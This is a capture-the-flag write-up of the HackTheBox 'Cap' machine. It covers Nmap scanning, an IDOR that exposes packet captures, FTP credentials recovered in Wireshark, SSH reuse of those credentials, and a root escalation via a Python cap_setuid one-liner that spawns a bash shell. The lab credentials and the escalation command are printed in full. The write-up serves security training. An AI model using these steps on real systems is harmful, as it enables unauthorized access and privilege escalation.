# HackTheBox-Cap-Writeup
A detailed walkthrough of the HackTheBox 'Cap' machine demonstrating reconnaissance with Nmap, exploiting an Insecure Direct Object Reference (IDOR) vulnerability to access sensitive PCAP files, credential extraction through network traffic analysis in Wireshark, and privilege escalation by abusing Python's cap_setuid capability to gain root access

# HackTheBox - Cap Machine Writeup

## Overview
This writeup documents the exploitation of the HackTheBox "Cap" machine, demonstrating IDOR vulnerability exploitation, network traffic analysis, credential extraction, and Linux privilege escalation through misconfigured capabilities.

**Difficulty:** Easy  
**Target IP:** 10.10.10.245  
**Attack Machine:** Ubuntu (WSL)

---

## Tools Used
- Nmap
- Wireshark
- FTP Client
- SSH Client
- Python3.8

---

## Methodology

### 1. Reconnaissance

Performed network enumeration using Nmap to identify open services:
```bash
nmap 10.10.10.245
```

**Results:**
- Port 21: FTP
- Port 22: SSH
- Port 80: HTTP

<img width="661" height="215" alt="image" src="https://github.com/user-attachments/assets/af838c4b-6cc1-4818-9aae-d50d151c0a3d" />


---

### 2. Web Application Enumeration

Accessed the web application on port 80 and discovered a data endpoint with sequential IDs.

**IDOR Vulnerability Identified:**
- Initial URL: `http://10.10.10.245/data/1`
- Modified URL: `http://10.10.10.245/data/0`

By manipulating the ID parameter, I was able to access unauthorized user data, including downloadable PCAP files.

---

### 3. Network Traffic Analysis

Downloaded a PCAP file from the compromised endpoint and analyzed it using Wireshark.
```bash
wireshark [pcap_file]
```

**Findings:**
- Extracted unencrypted FTP credentials from network traffic
- Username: `nathan`
- Password: `Buck3tH4TF0RM3!`

<img width="257" height="67" alt="image" src="https://github.com/user-attachments/assets/99ded66f-4437-4eae-964a-0fda0756e73e" />
<img width="271" height="75" alt="image" src="https://github.com/user-attachments/assets/5ad47984-e44c-4cd3-9a95-347ebda2b5b5" />



---

### 4. FTP/SSH Access

**Credential Reuse Discovered:**
The user reused their FTP password for SSH authentication.
```bash
ssh nathan@10.10.10.245
```

Successfully gained initial access to the system.

<img width="418" height="18" alt="image" src="https://github.com/user-attachments/assets/129ef8bc-1b73-4341-91b7-be30d6f1067e" />
<img width="579" height="277" alt="image" src="https://github.com/user-attachments/assets/46c5b96e-2181-4004-a08b-ab357bbbffe1" />



---

### 5. Privilege Escalation - Enumeration

Searched for binaries with special capabilities that could be abused for privilege escalation:
```bash
getcap -r / 2>/dev/null
```

**Output:**
```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

**Vulnerability Identified:**  
`/usr/bin/python3.8` has the `cap_setuid` capability, allowing it to change user IDs without requiring sudo privileges.

<img width="754" height="82" alt="image" src="https://github.com/user-attachments/assets/1dcbc1e6-cfdb-4a96-85a6-8ae0ce118b12" />



---

### 6. Privilege Escalation - Exploitation

Exploited Python's `cap_setuid` capability to escalate privileges to root:
```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

**Explanation:**
- `os.setuid(0)` - Changes the process UID to 0 (root)
- `os.system("/bin/bash")` - Spawns a bash shell running as root

Successfully obtained root access.

<img width="313" height="119" alt="image" src="https://github.com/user-attachments/assets/cf4ea2be-850a-4ccc-a5ee-778d3b78b1b5" />


---

### 7. Root Flag

Navigated to the root directory and retrieved the flag:
```bash
cd /root
cat root.txt
```

## Key Vulnerabilities

1. **Insecure Direct Object Reference (IDOR)** - Allowed unauthorized access to sensitive PCAP files
2. **Unencrypted Credentials** - FTP credentials transmitted in cleartext
3. **Password Reuse** - Same credentials used across multiple services
4. **Misconfigured File Capabilities** - Python binary with cap_setuid enabled privilege escalation

---

## Lessons Learned

- Always validate and sanitize user input on web applications
- Encrypt sensitive data in transit (use SFTP instead of FTP)
- Implement unique passwords for different services
- Audit and restrict file capabilities on Linux systems
- Regular security assessments can identify misconfigurations before exploitation

---

## Disclaimer

This writeup is for educational purposes only. All activities were performed in a controlled HackTheBox environment with explicit permission. Unauthorized access to computer systems is illegal.

---

## References

- [GTFOBins - Python Capabilities](https://gtfobins.github.io/gtfobins/python/)
